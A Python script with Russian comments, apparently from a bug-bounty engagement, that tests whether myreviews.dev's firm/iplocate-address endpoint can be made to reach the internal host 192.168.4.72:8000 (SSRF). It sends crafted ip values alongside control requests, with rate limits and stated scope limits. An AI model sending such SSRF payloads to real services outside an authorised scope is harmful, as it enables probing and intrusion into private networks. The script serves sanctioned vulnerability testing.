#!/usr/bin/env python3
# step18_ssrf.py — Шаг 18.1: SSRF через firm/iplocate-address (+ контроль suggest-address).
#
# Контракт (статика, шаг 18.0):
#   GET  firm/iplocate-address?ip=<строка>        Authorization: Bearer <JWT>
#   POST firm/suggest-address  {query, locations_boost[], count}   (прокси подсказок адреса)
# В UI ip берётся из https://api64.ipify.org?format=json — т.е. значение ПРИХОДИТ С КЛИЕНТА,
# а не вычисляется на сервере. Значит сервер обязан как-то обработать произвольную строку.
#
# Что проверяем:
#   C1  контроль воспроизводимости: публичный IP (уже давал 200, 2573 б)
#   C2  дифференциальный контроль: мусор вместо IP -> 400/ошибка (параметр доходит до логики)
#   C3  отсутствие параметра -> 400 (контракт)
#   T1  цель: 192.168.4.72
#   T2  цель: 192.168.4.72:8000
#   T3  цель со схемой: http://192.168.4.72:8000/  (проверка, подставляется ли ip в URL)
#   S1  suggest-address контроль: query=Москва -> 200 + suggestions
#
# Критерий находки (раздел 4 политики): ЗАЩИЩЁННОЕ ПОСЛЕДСТВИЕ — данные, которые может
# отдать только сервис на 192.168.4.72:8000. Blind-достижимость/тайминг доказательством НЕ являются.
#
# Ограничения: только 192.168.4.72:8000, никакого перебора адресов, пауза 3 с, ~8 запросов.
#
# Usage: python3 _tools/step18_ssrf.py

import json
import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step18_ssrf.txt"

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def get(path, token=None, label=""):
    """GET с паузой после. Возвращает (status, headers, text, elapsed)."""
    h = {"Authorization": f"Bearer {token}"} if token else {}
    t0 = time.time()
    try:
        r = S.get(f"{API}/{path}", headers=h, timeout=45)
        el = time.time() - t0
        return r.status_code, dict(r.headers), r.text, el
    except Exception as e:
        return -1, {}, f"EXC {type(e).__name__}: {e}", time.time() - t0


def post(path, token=None, body=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    h["Content-Type"] = "application/json"
    t0 = time.time()
    try:
        r = S.post(f"{API}/{path}", headers=h, json=body, timeout=45)
        return r.status_code, dict(r.headers), r.text, time.time() - t0
    except Exception as e:
        return -1, {}, f"EXC {type(e).__name__}: {e}", time.time() - t0


def show(tag, status, headers, text, el):
    log(f"### {tag}  http={status}  {el:.2f}s  bytes={len(text)}")
    ct = headers.get("Content-Type") or headers.get("content-type") or "—"
    srv = headers.get("Server") or headers.get("server") or "—"
    log(f"    Content-Type: {ct} | Server: {srv}")
    body = text.strip()
    log(f"    body: {body[:1200]}")
    if len(body) > 1200:
        log(f"    ... (обрезано, всего {len(body)} б)")
    log("")


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]

    log("=== STEP18.1: SSRF firm/iplocate-address ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log("аккаунт: ACC1 (своя фирма не требуется — экшен не про id фирмы)")
    log("")

    # --- Контроли ---
    st, hd, tx, el = get("firm/iplocate-address?ip=5.227.47.2", T1)
    show("C1 контроль: публичный IP 5.227.47.2 (ожидаем 200 + геоданные)", st, hd, tx, el)
    time.sleep(3)

    st, hd, tx, el = get("firm/iplocate-address?ip=notanip", T1)
    show("C2 диф.контроль: мусор 'notanip' (ожидаем 400/ошибку -> параметр доходит до логики)", st, hd, tx, el)
    time.sleep(3)

    st, hd, tx, el = get("firm/iplocate-address", T1)
    show("C3 контракт: без ip (ожидаем 400 'Отсутствуют обязательные параметры')", st, hd, tx, el)
    time.sleep(3)

    # --- Цель SSRF ---
    st, hd, tx, el = get("firm/iplocate-address?ip=192.168.4.72", T1)
    show("T1 цель: 192.168.4.72", st, hd, tx, el)
    time.sleep(3)

    st, hd, tx, el = get("firm/iplocate-address?ip=192.168.4.72:8000", T1)
    show("T2 цель: 192.168.4.72:8000", st, hd, tx, el)
    time.sleep(3)

    st, hd, tx, el = get("firm/iplocate-address?ip=http://192.168.4.72:8000/", T1)
    show("T3 цель со схемой: http://192.168.4.72:8000/", st, hd, tx, el)
    time.sleep(3)

    # --- suggest-address: контроль работоспособности + утечка ключа ---
    st, hd, tx, el = post("firm/suggest-address", T1,
                          {"query": "Москва", "locations_boost": [], "count": 7})
    show("S1 suggest-address контроль: query='Москва'", st, hd, tx, el)

    log("=== критерий: находка только при ЗАЩИЩЁННОМ последствии (данные внутреннего сервиса) ===")
    _l.close()


if __name__ == "__main__":
    main()
